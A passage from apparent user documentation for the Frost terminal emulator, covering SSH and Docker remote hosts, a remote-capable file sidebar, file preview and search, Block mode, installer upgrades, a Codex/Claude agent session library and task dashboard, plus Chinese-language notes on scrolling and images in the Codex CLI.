belongs in `user`, never as `host = "root@box"`. An explicit list wins,
`remote_hosts = []` included, so hosts deleted in the panel stay deleted.

The settings panel (Ctrl+Shift+O) has a Remote hosts section that adds,
edits and removes these entries in place; changes auto-save into the same
`[[remote_hosts]]` tables.

Auto-save preserves invalid and temporarily incomplete drafts instead of
deleting them while a field is being edited. A single application gate combines
the shared grammar with byte budgets and visual-spoofing checks, and the picker,
session launcher, and remote Files backend all re-run it before starting a
process. Length, control-character, and visual-format checks run before shared
semantic validation, so rejected `deploy` drafts never echo raw oversized or
direction-changing text into UI diagnostics. The first 128 entries may be active; later entries still round-trip and
remain editable but are shown as unavailable, while Add is disabled until the
count drops below 128.
The picker and Settings render a bounded 256-row prefix without truncating the
stored list; entry 129 is therefore still visible and diagnosed, and any
further drafts are explicitly reported as retained off-view. Arrow navigation
skips invalid/inactive entries, active selectors expose only the first 128,
and save feedback counts invalid active drafts separately from over-limit
retained drafts.

`deploy = "off"` (the default) connects plainly and runs `remote_shell`
(default `jsh`) as found on the destination. `"persist"` and `"incognito"`
bring jsh along through the family's `jsh-remote.sh`: when the local jsh is a
static build — which a Linux install now is — it lends itself, so nothing is
fetched from anywhere and the far side runs exactly the version that sent it.
Persist keeps jsh's dot-files and a cached binary in the destination's `$HOME`
so the next connection skips the transfer; incognito sandboxes `$HOME` and
deletes it on exit — inside a container the sandbox lives in its tmpfs, so
`docker diff` stays empty. An entry the config grammar rejects is shown in the
picker with its reason rather than hidden.

The grammar, validation and argv are shared with the whole jterm family
(`jterm_core::jsh_remote::RemoteHostConfig`); typing `ssh host` or
`docker exec -it name bash` into a jsh prompt reaches the same machinery with
no configuration at all.

The file sidebar (Ctrl+\, Files panel) browses these hosts natively — no
sshfs, nothing to install on the far side. A location picker above the tree
switches between Local and every configured entry (`ssh: …` / `docker: …`);
a plain interactive `ssh user@host -p 22` launched in a local pane is also
observed from the real foreground process argv and, after a successful staged
home probe, opens Files on one unique matching saved profile or a session-only
`temporary` target. For jsh's SSH launcher, Files reuses its verified
ControlMaster socket; a direct command's explicit ControlPath is likewise kept
as live execution metadata rather than saved profile identity. Joining a new
socket for the already visible host upgrades that route in place, retaining
the current root, loaded rows and expansion state. The old tree
stays intact while that probe runs or if it fails, and leaving SSH does not
discard the useful remote tree. Terminal/OSC text is never connection
authority; remote-command forms and options that could replay a local helper
are refused. Password-only authentication gets an actionable key/agent/control
socket notice because file probes are deliberately non-interactive. The
temporary tree's Terminal action starts a plain interactive SSH login instead
of injecting Frost's configured remote helper. A startup race gets one bounded
automatic retry; a still-live command then exposes Retry in the Files notice.
A remote tree is read one directory level at a time by running a small POSIX
sh probe script through `ssh` / `docker exec` stdin, with bounded output and
hard timeouts. Right-clicking a node (or the empty area below the tree, which
targets the root directory) opens a file-operations menu — New File, New
Folder, Rename, Delete (with a full-path confirmation), Copy, Cut, Copy Path,
Paste and Refresh — that works identically locally and remotely. Rows
multi-select with Ctrl+click (toggle) and Shift+click (range in visible
order); a right-click inside the selection applies Delete/Copy/Cut/Copy Paths
to the whole selection as one batch job (per-item failures never stop the
rest and are summarized; the delete confirmation lists the count and the
first few paths). The ⌕ header button opens an inline name filter over the
loaded tree — case-insensitive substring, matches keep their ancestors
(force-expanded while filtering), expansion is exactly restored on clear, and
no new directory scans happen. The adjacent **Hidden** toggle includes or
excludes dot-prefixed entries on both Local and remote backends; policy changes
reload under a new tree generation, so a slow response from the prior mode is
discarded. Same-root refreshes are stale-while-refresh: existing rows, loaded
descendants, and expansion state remain visible; a successful scan reconciles
entries by path and type, while a failed scan keeps the last-good snapshot and
shows the error inline. Reconciliation also retires selection, hover, drop, and
delayed-action targets whose rows disappeared. Root navigation is
transactional: Back/Forward, Parent/Home, breadcrumbs, the safe absolute-path
bar, and Open Folder scan a candidate before committing, so failure or an
out-of-order result leaves the current tree, selection, and expansion intact.
Successful history is capped at 32 entries and departed roots use an
authority/path/Hidden-bound eight-root cache whose affected parent snapshots
are precisely invalidated after file operations. The two-slot coordinator
allows one running scan and at most 16 queued scans per remote authority,
reports queue/run latency, applies classified 2–60 second cooldowns (an explicit
Retry bypasses once), retires expired unreferenced cooldown buckets, and while
Files is visible revalidates at most two oldest visible stale directories per
tick. Remote list v4 receives an
explicit `4096 + 1` limit and hidden policy, stops emitting at that bound, and
uses the extra entry to label a partial snapshot. Invalid UTF-8, non-component,
and duplicate paths never become actionable rows; directory symlinks render as
non-expandable files. Paste also
crosses locations: a remote entry pasted locally downloads, a local entry
pasted to a remote host uploads, and distinct remote filesystems relay through
a unique local temp path; saved and temporary live routes to one namespace
copy/move directly through the live socket. Files stream (never buffered whole, 512 MiB cap, group-kill
on timeout) and directories travel as tar; the probe refuses an existing
directory target before extracting, and a cut across locations deletes
the source only after the copy completes. Transfers report live progress in
the panel (uploads show bytes against the file's size) and can be cancelled
from the same notice — a cancelled transfer never leaves a partial file in
place. Dropping files or folders from the OS file manager onto the tree
imports them — onto a directory row into that directory, anywhere else into
the current root; remote locations go through the same upload channel with
progress and cancel. A drop is capped at 256 items and the transfer size
limit, and existing names are refused per item, never overwritten. Remote
operation failures surface inline in the panel rather than taking the tree
down. The Files header also offers **Terminal here**, which opens a new local
session at the visible tree root. On a remote tree it becomes **Remote terminal
(default dir)** and uses that same current profile's normal connection path,
which starts in the profile's default directory rather than pretending the
sidebar path can be transferred to a shell.

Remote-host config edits and hot reloads never reinterpret a saved numeric
index. The current tree and file clipboard are rebound only when the complete
old profile has exactly one active match in the new list. A removed, edited, or
duplicate/ambiguous identity fails closed to Local and invalidates old
selection, dialogs, delete confirmations, clipboard, drop plans, and transfer
feedback. Delayed file actions carry the tree generation and are rejected
after any root/location change. If the initial remote-home probe fails, the
panel returns to a usable Local tree, shows the bounded error inline, and lets
the profile be selected again for a retry.

### Local file preview

In **Files**, right-click a single local file and choose **Preview file**.
Ctrl+Click a supported path in local terminal output to review the exact path
and any source-location fallback before choosing **Read local file** (matching
web links, which also open on Ctrl+Click). Hold Ctrl over a path or link to
underline and highlight just that target. Release Ctrl or move away to hide
the hint. Underlines printed by terminal programs stay visible. Plain clicks
still focus the terminal or start a selection. Terminal references stay within the
originating local terminal's working directory.

**Go to line** reveals and highlights a one-based source line. A terminal
reference with a reported column also brings that character into view and
highlights it. Columns count Unicode characters starting at one. Enter
`12:5`, `L12:5` or `#L12:5` to jump to a specific character. With **Find**
open, `F3` and `Shift+F3` start at that character and wrap at the file ends.
In the Find field, press `Ctrl+Down` or `Ctrl+Up` to visit the first match on
the next or previous matching line. `Ctrl+Home` and `Ctrl+End` select the first
or last indexed occurrence. These keys respect **In selection** and custom
bindings. Hover over the match count to see available shortcuts.
In **Find**, press `Alt+G` when unassigned, type a match number and press
`Enter`. You can also enter `@4` in **Go to line** for the fourth match.
Numbers count individual occurrences within the current search scope, starting
at one. Press `Esc` to cancel or `F3` to continue after a successful jump.
The toolbar offers **Copy text**, **Copy line**, **Copy path**, and **Reload**. To copy
several lines, enter a range such as `8-12` or `#L8-L12` in **Go to line**,
or click the first line and Shift+click the other end. Further Shift+clicks
adjust the range from the same anchor. **Copy lines** keeps the original line
separators in source order and omits the last line's terminator.

**Find** starts in literal mode with **Case** enabled. Select **Regex** or
press Alt+R in the focused field if the shortcut is unassigned. Rust regular
expressions run on each source line and skip empty matches. Both modes support
**Whole word**. **Prev** and **Next** wrap and reveal the active occurrence
horizontally. Queries accept up to 256 characters. Invalid expressions show
an inline error. The preview indexes up to 4,096 matches and adds a plus sign
when more exist. **Partial scan** indicates that the regex scan budget ran
out. You can still navigate the matches already indexed. Ctrl+R reloads the file.

To search a section of a file, select one or more lines before enabling
**In selection**. In the Find field, Alt+S toggles this option when unassigned.
Edits to the query and jumps between matches keep the original line range.
**Copy N lines** uses the same scope, and locations retain their original line
numbers. If a reload removes an endpoint, matching pauses. Uncheck the option
or close Find to search the whole file again.

Use **Copy location** for the selected source line, column or range. For example,
`/work/src/lib.rs:12:5` points to character 5 on line 12, while
`/work/src/lib.rs#L8-L12` covers lines 8 through 12. The copy uses the full
path and the committed selection, including the start of an active Find hit.
With focus in **Go to line** or **Find**, Ctrl+Alt+Y does the same when unassigned.

In the focused Find field, press Ctrl+Y to copy the active match. Use F3 to
select a match first. Press Ctrl+Alt+Shift+Y or click **Copy hits** to copy
every match in file order, including repeated matches on the same line.
Original case is preserved. Entries are separated by LF with no trailing LF.
Both actions respect **In selection**. The shortcuts apply when unassigned.
An incomplete search disables bulk copy. **Copy hits** checks the matched
text itself, so unsafe characters elsewhere on the line do not block it.

Click **Copy N lines** to copy each matching source line once in file order.
With focus in **Find**, Ctrl+Shift+Y does the same if the shortcut is unassigned.
The copy keeps indentation, tabs and each included line’s LF or CRLF separator
except for the last terminator. A partial scan, truncated results, an unsafe
matching line or a failed reload disables this action.

Reload reads
the resolved filename and keeps the last preview available during a read or
after an error. PNG and JPEG previews show pixel dimensions and offer **Fit
image** and preset zoom levels from 25% to 400%. At 100%, a source pixel maps
to a display pixel. Reads are limited to 64 KiB for UTF-8 text and 2 MiB for
PNG/JPEG images, with a 4096-pixel edge and 4-megapixel image limit.

### Block reading workspace

Block Mode shows its reading state in the workspace header instead of a separate
toolbar row, so the terminal keeps that height and selection changes never
reflow it. A status pill reads **Live · N blocks** (green dot; click to browse
and search blocks) or **Reading · N selected · N new** (accent dot; click to go
live). While reading, **‹ / ›**, **Details** and **Review selection** appear next
to it. Narrow windows move these controls into **Actions**; Escape dismisses that
menu without sending input to the shell. **Details** opens a bounded, read-only
snapshot of the selected (or newest) retained block. Details show command and working-directory capture,
exit/duration, lifecycle evidence, row retention, and text-output provenance.
Large previews are explicitly clipped; images remain in the terminal grid.

**‹ / ›** retrace up to 64 block visits in this pane. They use stable block IDs and
skip evicted records. Reading a selected block pins the viewport even if it began
at the live edge. New retained completions are counted without pulling the reader
to the bottom. Going live (the Reading pill) explicitly clears block selection and
resumes following. In Block mode, you can keep reading while editing a command.
Submitting it with Enter or the send button returns to the bottom and follows
the new output.

Finished cards select with a left click on their prompt row (Shift extends,
Ctrl+Shift toggles); the focused selection gets an accent outline and glow. When
the first row has blank room after the result badge, the card shows **copy**
(copies the whole block) and **⋯** (the block menu, also on right click).
Scrolling and normal terminal input retain their established behavior.

**Review selection** (also Ctrl+Shift+I or Enter on a selected block) opens a
nonexecuting review before inserting selected commands in terminal order. Enter
inside the review does not insert; use **Insert into prompt · not run**. The pane,
selection, command text, paste mode and prompt safety are checked again before
insertion. A changed or evicted selection fails closed. Without bracketed paste,
only the first logical line is inserted, and the review says so. Escape closes the
review without writing to the PTY. Review controls pause in alternate-screen apps.
Use ↑ / ↓, Page Up / Page Down or Home / End to scroll. In compact layouts the
heading, status and actions scroll with the preview. Comparison navigation stays
at the bottom whenever there is enough room.

Choose **Compare Output with Previous Run** in the command palette or click
**Compare previous** when reviewing one block. Frost looks back from the selected command
or the latest completed command in this pane. Both the exact command and the
recorded absolute directory must match. When the shell omits the starting
directory, Frost may have only the directory at completion. A path alone cannot
identify a remote host. If the nearest match has lost its output, comparison stops there. To pick
the pair yourself, select two finished commands and choose **Compare output**.
Neither action reruns commands or changes the selection. Automatically paired
reports omit the selection export buttons.

F7 and Shift+F7 cycle through the changes shown in the report. The first press
selects the first or last change. Each group of adjacent removed (`-`) and added
(`+`) lines counts as one change. The toolbar shows the current position and the
first changed line on each affected side, counting from 1.

Select **Added**, **Removed** or **Replaced** to navigate just that type of
change. Replacements contain both added and removed lines. Ctrl+F7 and
Ctrl+Shift+F7 cycle through the nonempty types and **All**. F7 and Shift+F7
then visit only the matching groups. Counts cover the groups shown in the
report. The filter leaves the report and **Copy comparison** unchanged.

Long unchanged sections fold by default, leaving three lines of context around
each change. Ctrl+G toggles the full view while keeping the same change selected.
Use Ctrl+C or **Copy change** to copy just that group and any end-of-line notes.
If capture, alignment or display limits apply, the excerpt starts with the
comparison summary. **Copy comparison** always copies the unfolded report,
including source details and any limits.

To copy one side of the selected change, use **Copy before** (Alt+1) or
**Copy after** (Alt+2). Frost copies the original lines from the snapshot,
including tabs and line endings, without adding diff markers or a final
newline. Missing or unsafe sides are disabled. Both actions require a complete
comparison.

Clear Blocks retains the existing single-level undo, subject to scrollback and
capture budgets. Undo does not restore cleared bookmarks or block selection.

### Source install upgrades

`./scripts/install.sh` installs the executable to `~/.local/bin` by default.
`--prefix PATH` selects `PATH/bin`; `--bin-dir PATH` overrides only the binary
directory. Existing binaries are replaced atomically.

The configuration is installed to `${XDG_CONFIG_HOME:-$HOME/.config}/frost/config.toml`.
A missing config is created from the bundled defaults. An existing config
without an installation record is adopted unchanged. The installer records its
template beside the config in `.config.toml.installed-defaults`; subsequent
installs compare the old and new **template fields**, including nested tables.
Changes only to values, comments, ordering, or array lengths keep the config
byte-for-byte and create no backup. Optional sections, custom colors, and fields
materialized by the running application do not count as a template update.
Added, removed, or renamed template fields trigger a private
`config.toml.backup.<unique suffix>` copy and atomic replacement with the new
defaults, unless the current config already has the new fields. The template
record advances only after a successful update. Copy selected custom settings
back from the backup after a field change, or use `--no-config` to skip both
config and template-record updates.

Comparison uses Python 3.11+ `tomllib`, or `tomli` on older Python 3 versions.
If the parser is unavailable or either file cannot be parsed, the installer
reports the reason and keeps the existing config. Symlinked configs are left
unchanged. `--dry-run` does not write binaries, configs, or backups.

An already-running terminal keeps its current process; restart it to use the new
binary and configuration. If an older copy comes first in PATH, the installer
prints the conflicting path.

### Keyboard block actions

In Block mode, select a retained block (for example with `Ctrl+Up`), then
press `Shift+F10` to open its actions. Use Up/Down, Home/End, Enter and Escape in
the menu. Opening preserves the selected range and the current prompt draft;
commands are not inserted or run merely by opening the menu.

The chord is configurable as `block:menu` in the keymap, and Help shows its current
binding. Rebinding or removing it removes the default shortcut. It applies only
to an existing selection in an idle primary-screen terminal whose shell still owns
the foreground process group, outside IME preedit;
in Chat/Normal mode or without that context the key continues through normal terminal input. Files keeps
its own focused `Shift+F10` menu behavior.

## Agent session library

Open **Agents** in the tab bar, choose **Agent Sessions: Resume Codex / Claude**
from the command palette, or press **Ctrl+Alt+Shift+G** (`agent:sessions`,
configurable in keybindings).

The library discovers existing Codex and Claude conversations across projects,
including compressed Codex history. Search titles, project paths, branches,
session IDs and recent conversation text; filter by provider or last recorded
activity. Select a row to inspect its directory, branch and recent conversation,
then press **Enter** or **Resume in new tab**. The native PTY starts the provider
with an exact session ID and original working directory. Reopening a session
already resumed in this window focuses its tab. **F5** refreshes. **Escape** first
cancels the name/tag editor or leaves bulk organizing, then withdraws a
live-session warning, and otherwise closes the library.

Discovery runs on a bounded background worker. While the library is open it
rescans five seconds after the previous scan *finished* (a slow scan never
triggers back-to-back rescans) and reloads the shared library only together with
a scan. Opening the library, **Refresh** and **F5** all do the same full refresh:
rescan, reload names/tags/pins, and re-check the selected conversation. It honors
`CODEX_HOME` and `CLAUDE_CONFIG_DIR`. Transcript activity is
explicitly historical: it does not claim a stale conversation is still running.
Missing project directories or session files are reported before resume, and
archived Codex conversations must be unarchived with Codex first. The library
reads local history without modifying it or calling a model service.

Frost uses the shared `jterm_core` session catalog and read-only Workspace
controllers. See [the production core receipt](packaging/jterm-core-production.json)
for the exact Git revision that Cargo locks for the core, engine and runtime.
The shared session actor handles
terminal and Vim9 PTY input and output. Frost retains its title admission,
outbound sanitization, RIS title retention and display projection. The
`packaging/jterm-core-*` archives record earlier source revisions with their
Git tree and SHA-256.

The session library ranks exact IDs and titles ahead of incidental preview matches.
Choose **This folder** to include the captured terminal directory and its subfolders,
or cycle **Best match / Recent / Live first** with the sort button or **Ctrl+S**.
Results use explicit 80-row pages; **Page Up/Down**, **Home/End**, and **Ctrl+L**
provide keyboard navigation. A background refresh never changes the selected
conversation: if a refresh removes it from the list, it stays selected but hidden,
its actions pause and any queued resume is withdrawn until you select again. Your
own search, filter, scope, sort and **Clear filters** select the first match, as in
Anvil, Forge and Ember, so typing a search and pressing Enter resumes its top hit.
Opening the library keeps the previous selection only while the current filters
still list it; otherwise it starts on the first match. When your own archive,
restore, unpin, name/tag or batch change moves the selected conversation out of
the view, it stays selected (never replaced) and the details say which view
finds it again. Long searches are kept whole; an over-limit search shows an
explanation instead of being cut short (which could drop a `-tag:` exclusion), and
only an implausibly large paste (over four times the 4,096-byte limit) is refused,
keeping the previous search.

Use **Pin session** to keep a conversation in the default empty-search view,
**Pinned only** to narrow the library, and **Previously resumed** or the
**Recently resumed** sort to inspect legacy recorded resume history. Pins now use
the shared source-qualified workspace database; new workspace activity appears in
the sidebar's recent conversations and managed runtime state. The legacy resume
receipts remain available for migration. Provider transcripts are never changed.

Selecting a session checks its directory and agent installation in the
background. When the latest scan observed another Codex/Claude process already
running the selected conversation (and it is not a tab of this window), the first
**Resume**/Enter only shows that warning; choose **Resume anyway** (or press Enter
again) to start a second CLI on the same history. A repeat within 0.6 seconds of
the warning appearing is ignored, so a double-click or a quick double Enter cannot
confirm it unread. Selecting another conversation, a refresh that no longer lists
it, or **Esc** cancels the warning, and a confirmation covers only the attempt it
started: if that readiness check or launch fails, the next Resume warns again.
The details show the exact resume command once the background check has computed
it, and **Copy resume command** copies it, including an
`env CODEX_HOME=…`/`CLAUDE_CONFIG_DIR=…` prefix when the history lives in another
provider home, and confirms with a toast; neither touches the project directory
or history file on the UI thread. Confirming performs a fresh check
before opening; changing selection
or closing the picker cancels a pending confirmation. The primary action stays
visible while the conversation preview scrolls. Existing live tabs remain
switchable even if their original CLI executable has since disappeared.

### Organize conversations and projects

Choose **Name and tags…** to give a session a recognizable local name and up to
12 comma-separated tags. The editor checks the shared limits as you type (names
up to 160 bytes, tags up to 32 bytes each) and disables **Save details** with an
explanation while a draft is over them. **Saving library…** and disabled pin,
archive and organize controls reflect only this window's own pending writes, not
the periodic reload of other terminals' changes. **Save details** writes both
together; cancelling leaves
the saved organization unchanged. The editor owns keyboard input, so Enter while
editing cannot accidentally resume a conversation. Names, tags, pins, archive
state and resume history are shared with Anvil, Forge and Ember.

**Archive in library** moves a conversation out of the default active view.
Choose **Archived here** to find it and **Restore to library** to bring it
back. This is reversible organization of the shared library; provider histories,
worktrees and running processes remain intact. **Provider archived** in the
activity filters still refers to the provider's own saved state.

Search also supports `provider:codex`, `project:"my project"`, `tag:review`,
`status:waiting`, `is:pinned`, `is:live`, `is:archived`, quoted phrases and negative
terms such as `-tag:done`. Invalid filters show an explanation. The **Projects**
browser lists every discovered project with conversation, live, waiting, pinned
and archived counts; select a project to scope the library to its directory and
subdirectories. **Clear filters** returns to the active library.

### Task management workspace

With **Experimental Tasks dashboard** enabled in Settings, **Tasks** opens the
task workspace from the session library; **Saved sessions** returns to saved
conversations. Task controls combine provider, project, text and lifecycle
filters, with **Needs you first**, **Recently updated**, **Oldest update**,
**Task name** and **Project**
ordering. Rows show project, branch, last update, validation state and observed
session attachment. Project ordering groups rows under their repository.

**Previous**, **Next** and **Next needs you** move through the filtered tasks.
Navigation keeps review drafts attached to their task identities and does not
start, stop or approve an agent. Existing native start, review, diff, validation
and approval controls remain on the selected task's detail card.

**Ctrl+Alt+Shift+T** (`task:toggle`, also the palette's **Toggle Tasks
Dashboard**) shows or hides the Tasks dock; with the dashboard disabled it explains
how to enable it. When tasks need you, the **Tasks** switcher, the session
library's **Tasks** button and the tab bar's **Agents** button show the count;
hover for a breakdown such as "2 tasks need you: 1 approval, 1 reply". While a
Tasks field (search or review feedback) has keyboard focus it owns typing: keys it
does not use (arrows, Tab, Enter in the feedback field, stray Ctrl letters) never
reach the terminal, move a block selection or run a terminal binding such as
paste, copy, Ctrl+C/D or a block command. App shortcuts still work: the command
palette, tab switcher, help, tab and pane commands, font zoom, scrolling and the
Tasks and dock toggles. The toggles also work while the **New task** composer is
open. Press **Esc** or click the terminal to return.

#### Focus on the tasks that need you

The **Needs your attention** inbox separates approval requests, questions,
validation problems, work ready for review and failed runs. Counts follow the
current search, provider and project scope. Choosing a category preserves your
search and project; choosing a normal lifecycle view clears the category.
**Clear filters** resets both. **Next needs you** visits only visible matches.

Task search accepts fields such as `provider:codex`, `status:review`,
`validation:failed`, `runtime:native`, `project:"my project"`, `branch:fix`,
`id:...`, `is:running` and `attention:approval`. Use quoted phrases, negative
terms such as `-status:done`, and comma-separated alternatives such as
`provider:codex,claude`. **Search syntax** explains the grammar. Invalid queries
show an explanation and no matches, while preserving the selected task and its
draft.

Opening a task now goes straight to its inspector. In a narrow dock, **Tasks**
and **Selected task** switch between the list and inspector. A wide dock shows
them side by side with independent scrolling, and larger text returns to the
single-column view. The selected task's controls no longer sit below every
other task in the workspace. Previous/next navigation stays visible above the
inspector.

Each row and inspector explains the **Next step**, with current blocking or
failure details when available. Lifecycle, validation and observed runtime
activity remain separate. Approvals, start/recovery, review and validation
controls appear before the retained transcript and earlier turns. Switching
back to the list, hiding the inspector or filtering the task out retires its
old UI actions while keeping its feedback draft.

#### Create work from a goal

**New task** opens a multiline goal composer with a local Git project path,
provider, optional name and optional validation command. Goals are bounded to
16 KiB. A validation recipe requires an explicit absolute shell path and a
single-line command. Both Agent work and authored validation use the project
root inside the isolated worktree.

**Create task** prepares the worktree in the background and leaves every
provider in **Created**. Review the task and explicitly choose **Start …** or
**Open …**. Invalid inputs and creation errors retain the draft. **Close draft**
hides it; **Continue draft** restores it. Enter in the goal field adds a line.
Task goals and unfinished drafts remain in this running window and need to be
entered again after restarting Frost.

Authored tasks without a validation recipe expose **Accept reviewed work**
after the Agent has stopped and the task is ready for review. Tasks with a
recipe keep **Run validation → Mark complete**. These actions use the shared
lifecycle and live-stream checks. Opening an authored task in a CLI requires
the existing AI/context-sharing consent and prepares an on-disk task brief;
the launch notice gives its path so the user can ask the CLI to read it. No
input is injected into the terminal.

#### Hide and restore tasks

**Hide task** is enabled only when the task can be hidden; otherwise the card
says what must stop first (the Agent, its native session or a validation). Hiding
confirms with a toast and keeps the worktree and evidence. **Hidden (N)** lists
hidden tasks (searches such as `is:archived` work there) with read-only details
and a single action, **Restore**, which returns the task to the lifecycle state it
had when hidden and shows it in the workspace again, with its native transcript
and evidence. Restoring never starts an Agent, reruns validation or accepts
work. The Hidden view is a browsing mode of the open dashboard: opening or
toggling the dock, switching panels and creating a task return to the
workspace, and the view closes itself once nothing hidden remains. There,
**Clear filters** resets only the search, provider, project and sort; the
workspace's quick view and attention filter are kept for when you return.

Native sessions parked at an approval or a review point poll slowly. Your own
**Deny**, review reply, **Finish** or **Cancel** briefly switches to fast polling
so the outcome appears promptly. Native phases, approval kinds and exit reasons
use readable labels.

#### Inspect the actual work

**Task details** shows the shared task inspector, including the goal and
validation information. Native tasks show current file changes, retained
earlier turns, user feedback, command summaries, affected files and available
exit details. Shortened responses and omitted history are labelled. These
views use the runtime's retained records; approval controls stay with the
current task and keep their existing restrictions.

#### Organize multiple conversations

The saved-session library's **Bulk organize…** mode provides independent
checkbox selection. **Select visible page** adds the current page; **Clear
selection** clears all checked identities. The header reports the complete
selection and how many conversations are hidden by the active filters.
Filtering, sorting and refreshing preserve checked identities.

Pin, unpin, archive, restore, add one tag or remove one tag for up to **256**
conversations in one atomic batch. Actions include the hidden checked
conversations. Aliases, other tags and resume history are preserved. The batch
tag is checked as you type with the same rules the save applies (one tag, at
most 32 bytes, no commas or control characters); **Add tag** and **Remove tag**
stay disabled with the reason shown until it is valid. Errors
retain the selection and tag draft. **Finish organizing** returns to normal
conversation actions; Enter in bulk mode never resumes a conversation.
Archive and restore affect the shared local library and preserve provider
transcripts.


### Antigravity CLI 主屏阅读

在本地终端运行 `agy` 开始对话。用 `agy --continue`（或 `agy -c`）继续最近的会话，
用 `agy --resume <ID>` 或 `agy --conversation <ID>` 恢复指定会话。带初始问题启动可用
`agy -i "解释这个项目的测试入口"`。主屏会话支持滚轮、`PageUp` / `PageDown` 和选取复制。
翻到顶部时只显示本次命令的输出。
切到备用屏后，翻页由 agy 处理。未登录时，agy 1.6.4 会先显示登录选项。
可以用上下键移动，按两次 `Ctrl+C` 退出。`agy agentview --needs-you` 使用原生会话导航。
`agy -p`、`--print`、`--prompt`、`--hub` 和管理子命令均不启用对话阅读。
缩放窗口时，打印任务和 Agent View 会直接更新尺寸，不等待主屏对话的重绘间隔。
用 `JTERM_AGENT_SCROLLBACK=0` 启动终端可关闭主屏阅读适配。

### Claude / Codex CLI 会话滚动

本地终端默认让 Claude 使用 classic renderer。Codex 按自己的 `[tui]` 设置选择渲染模式，
支持备用屏幕的侧栏及其中的图片预览。主屏会话可拖动右侧滑轨阅读历史，
滚动范围受终端的 scrollback 容量限制。
活动会话的阅读范围从当前 Claude/Codex 命令开始，不包含之前的 shell 内容。
历史仅保留真实滚出顶端的输出；屏幕重绘和临时全文/备用界面的画面不会追加为历史页，
备用界面也不会显示主屏历史滑轨。退出 CLI 后恢复普通终端历史。
活动中的 Claude/Codex 会话可直接用 `PageUp` / `PageDown` 翻页，每页保留两行
上下文；滚轮有连续过渡，触控板保留小于一行的移动量，右侧滑轨可直接拖动。
向上阅读时新输出不会抢走阅读位置。全屏应用继续使用自身的按键和鼠标协议。
`Ctrl+PageUp` / `Ctrl+PageDown` 切换标签时，后台终端保留各自尺寸，避免其他标签的
输入框高度变化触发 Codex 重绘历史；实际窗口尺寸变化在该标签重新显示时应用。
新会话、任务终端和恢复的会话采用相同设置，不改写 CLI 配置文件。

在 Codex CLI 0.179.0 的输入框中执行 `/agents` 可打开 Command Center。聚焦文件预览时，按 `Ctrl+X` 再按 `c` 可回到输入框。

本地全屏 Codex 支持 Command Center、对话和文件预览分别滚动。将鼠标移到要阅读的栏上滚动，分隔线和其他栏保持原位。连续滚动和反向滚动会缩短过渡时间，避免画面落后于滚轮。每格滚动的距离仍由 Codex 决定。切换文件、调整窗口或多栏同时变化时，如果无法确认哪个区域在滚动，终端直接显示最新画面。

在本地全屏 Codex CLI 中，直接按住左键拖选文字，按 `Ctrl+Shift+C` 复制。按住 `Alt` 拖动可按矩形选取。单击链接和滚轮滚动仍可用。通过 SSH 等方式运行时，可以按住 `Shift` 拖选。

拖选期间，Frost 保留按下时的画面，松开后恢复显示最新输出。状态提示刷新或文字变色时，选区保持高亮。选中文字被替换后，整块高亮会消失，即使相同文字再次出现也不会重新亮起。此时仍可复制拖选时的原文。

在本地全屏 Codex CLI 会话中，可以直接操作回复和侧栏里的图片。

- **左键单击** 用系统默认图片查看器打开预览图。
- **`Ctrl` + 左键单击** 复制预览图到剪贴板。已有的链接仍优先按链接处理。
- **`Ctrl+Shift+V` 或 `Shift+Insert`** 粘贴文字或将剪贴板中的截图添加为附件。
- **`Shift+Enter`** 在输入框里换行，继续编辑草稿。

打开或复制的图片保留 Codex 发给终端的像素，分辨率可能低于原文件。
图片粘贴已在 Codex CLI 0.179.0 上验证。使用旧版时可直接按 `Ctrl+V` 让 Codex 读取截图。
图片剪贴板功能在 X11 下使用 `xclip`，在 Wayland 下使用 `wl-clipboard`。

通过 SSH 连接后，在远端全屏 Codex CLI 中按 **`Ctrl+V`** 可添加本机截图。看到 `[Image #1]` 后再发送。
终端会复用已有 SSH 连接，或对已信任的主机使用免交互认证，无需转发 X11。
仅上传纯图片剪贴板中的 PNG、JPEG、WebP 或 GIF，单张上限 8 MiB。
图片保存在远端私有目录 `/tmp/jterm-codex-<随机值>/`，供稍后提交时读取，直至用户或系统清理。
此流程已用 Codex CLI 0.180.0 验证。

在 Codex CLI 的全屏模式下，单击回复里的图片链接即可预览。
在本地全屏 Codex CLI 0.180.0 中，按 `Ctrl+X` 再按 `t` 打开 **Open in sidebar**。
用方向键选中 **Files** 下的文件，按 `Enter` 只在侧栏预览。单击回复里的文件链接也能预览。
要编辑源码或文本文件，在列表中直接按 `e`，或在预览获得焦点后按 `e`。Vim9 会打开原文件，沿用你的 `~/.vimrc` 和插件。
用 `:wq` 保存退出，或用 `:q` 退出未修改的文件，回到原会话和预览。无法核对原文件路径时不会启动 Vim。
打开预览后，按 `Ctrl+X` 再按 `s` 聚焦侧栏，按 `Ctrl+X` 再按 `z` 可放大或还原预览。
按 `Ctrl+X` 再按 `c` 回到主输入框。
打开多张图片后，用 `←` 和 `→` 切换，按 `Esc` 关闭当前预览。

本机前台运行 Codex CLI 时，鼠标移到回复中的 `sandbox:/mnt/data/…` 路径上会显示手形指针。单击路径即可在右侧 **Files** 中预览图片、报告、表格或 ZIP 文件，无需按 Ctrl。拖选文字不会打开文件。文件须位于本机的 `/mnt/data` 目录内，远程会话和符号链接不支持本地预览。

在本地全屏 Codex 中，单击文件链接即可预览。按 `Ctrl+X` 再按 `s` 聚焦侧栏。当底栏同时显示 `c copy path` 和 `p show path` 时，可以使用下表中的快捷键。
按 `Ctrl+X` 再按 `z` 放大预览。在 Codex CLI 0.179.0 中，即使窗口仅有 20–24 列，只要放大后底部两行分别显示 `esc close` 和 `c copy path …`，快捷键仍可用。窗口更窄时请先加宽。没有路径视图的旧版（如 0.172.0-alpha.2）保留原生按键。

**原生文件预览**　聚焦 Codex 侧栏后按 `o`，或双击标签上的文件名，Frost 会在右侧 **Files** 中显示文件。即使 Codex 提示无法预览，只要能显示完整路径，仍可尝试。要编辑源码仍可在 Codex 侧栏按 `e`。

聚焦原生预览时可使用下列操作。鼠标悬停在按钮或页码框上可查看快捷键。已绑定其他命令的组合键保留原有用途。点击终端后，快捷键交还给终端。

| 操作 | 效果 |
| --- | --- |
| **Prev** / **Next** 或 `Alt+PageUp` / `Alt+PageDown` | 上一页或下一页，也可直接按 `PageUp` / `PageDown` |
| `Alt+Home` / `Alt+End` | 第一页或最后一页 |
| **Back** / **Forward** 或 `Alt+←` / `Alt+→` | 按访问顺序后退或前进。文本页还会恢复上次的滚动位置 |
| **Mark** / **Unmark** 或 `Alt+M` | 在多页预览中添加或移除书签。文本页会记住标记时的滚动位置 |
